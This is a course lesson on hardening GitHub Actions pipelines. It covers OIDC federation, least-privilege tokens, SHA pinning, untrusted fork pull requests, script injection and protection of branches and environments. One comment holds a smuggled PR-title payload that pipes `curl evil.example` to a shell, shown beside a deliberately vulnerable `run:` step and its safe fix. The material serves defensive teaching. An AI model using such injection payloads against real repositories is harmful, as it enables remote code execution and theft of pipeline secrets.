---
title: Securing pipelines
module: 5
position: 1
minutes: 35
objectives:
  - Replace long-lived secrets with OIDC and least-privilege tokens
  - Pin and review third-party actions and dependencies
  - Handle untrusted pull requests and script injection safely
  - Protect runners, branches and environments
skills: [software-supply-chain-security]
sources:
  - title: "GitHub Docs: Security hardening for GitHub Actions"
    url: https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions
  - title: "GitHub Docs: About security hardening with OpenID Connect"
    url: https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect
  - title: "GitHub Security Lab: Keeping your GitHub Actions and workflows secure: Preventing pwn requests"
    url: https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/
  - title: "OpenSSF Scorecard"
    url: https://github.com/ossf/scorecard
---

## Why this matters

A CI/CD system holds the keys to production: cloud credentials, registry tokens, signing identities, deployment rights. It also runs code from many sources: your developers, pull requests, third-party actions and packages. That makes pipelines a favourite target. In 2025, a compromised popular GitHub Action (`tj-actions/changed-files`) leaked secrets from thousands of repositories' logs. Securing pipelines is now part of the job.

## No long-lived cloud keys: OIDC

Instead of storing an AWS key or Azure secret, the workflow requests a short-lived identity token from the CI provider and exchanges it for temporary cloud credentials. The cloud trusts only specific repositories, branches or environments.

```yaml
permissions:
  id-token: write
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy-shop-production
          aws-region: eu-central-1
```

The IAM role's trust policy allows only tokens whose subject is `repo:mati-tech/shop-api:environment:production`, so a workflow from a feature branch or another repository can't assume it. Azure, Google Cloud, Vault, PyPI and npm support the same pattern.

## Least privilege everywhere

- Default `permissions:` to read-only at the workflow level; grant `packages: write`, `id-token: write` only to the jobs that need them. Set the repository default to read-only.
- Separate roles for plan/test (read) and deploy (write), per environment.
- Scope remaining secrets to **environments**, not the whole repository or organisation.
- Prefer fine-grained, expiring tokens over personal access tokens tied to people.

## Third-party actions and dependencies

Every `uses:` runs someone else's code with your job's permissions.

- **Pin actions to a full commit SHA**, not a moving tag: `uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`. Tags can be moved to malicious code; SHAs can't. Dependabot and Renovate update pinned SHAs.
- Prefer actions from verified publishers; review what small community actions do (or copy the few lines you need into a script).
- Use an allow-list of actions at the organisation level.
- Pin and verify your own dependencies (lock files with hashes), as in lesson 3.2.
- Check projects with **OpenSSF Scorecard** and tools like `zizmor` that audit workflows.

## Untrusted code: pull requests from forks

Workflows triggered by `pull_request` from forks run without secrets and with a read-only token: safe by design. Danger comes from:

- **`pull_request_target`** and **`workflow_run`**: run with secrets and write tokens in the context of the base repository. If they check out and run the PR's code (`npm install`, tests), an attacker's PR can steal secrets ("pwn request"). Use them only for trusted operations like labelling, never to build untrusted code.
- **Self-hosted runners** on public repositories: a malicious PR can run code on your machine and persist. Use ephemeral, isolated runners, and never for public fork PRs.

## Script injection

Expressions are substituted into scripts **before** the shell runs, so attacker-controlled text (PR titles, branch names, issue bodies) can become commands:

```yaml
# DANGEROUS: a PR title like  a"; curl evil.example | sh; echo "  runs as code
- run: echo "PR title is ${{ github.event.pull_request.title }}"

# SAFE: pass through an environment variable and quote it
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR title is $PR_TITLE"
```

## Protect what triggers deployments

- Branch protection or rulesets on `main` and release tags: required reviews (including on workflow file changes via CODEOWNERS), status checks, no force pushes.
- Environment protection for production (required reviewers, branch/tag restrictions).
- Audit logs for who changed workflows, secrets and settings.
- Mask secrets in logs (automatic for registered secrets; use `::add-mask::` for derived values) and never echo them.

## Common mistakes

- **Cloud admin keys stored as repository secrets.**
- **Actions pinned to `@main` or `@v1`.**
- **`pull_request_target` workflows that check out and build the PR's code.**
- **Untrusted input inside `${{ }}` in `run:` scripts.**

## Try it

1. Review this step and fix it: `- run: git checkout ${{ github.head_ref }} && make test`.
2. Why does pinning an action to a SHA protect you, and what's the trade-off?

Possible answers: 1. `github.head_ref` (branch name) is attacker-controllable and injected into the shell; pass it via `env:` (`HEAD_REF: ${{ github.head_ref }}`) and use `"$HEAD_REF"`, or better use `actions/checkout` with `ref:`; also make sure this runs in a `pull_request` context without secrets. 2. A SHA identifies an exact, immutable version, so a compromised maintainer moving a tag can't change what you run; the trade-off is that you must update pins deliberately (automate with Dependabot/Renovate and review the changes).

## Summary

- Use OIDC for short-lived cloud credentials restricted to specific repositories, branches and environments.
- Least-privilege tokens per job; secrets scoped to environments.
- Pin actions to SHAs, review third-party code, audit workflows.
- Never run untrusted PR code with secrets (`pull_request_target`, self-hosted runners); avoid script injection via `env:`.
- Protect branches, workflow files and environments; keep secrets out of logs.

## Key terms

- **OIDC federation:** Exchanging a CI identity token for temporary cloud credentials.
- **Least privilege:** Granting only the permissions required.
- **Pinning to SHA:** Referencing an exact commit of an action.
- **Pwn request:** An attack where a pull request runs code in a privileged workflow.
- **Script injection:** Untrusted input interpreted as commands.
- **Ephemeral runner:** A runner used for one job and then destroyed.
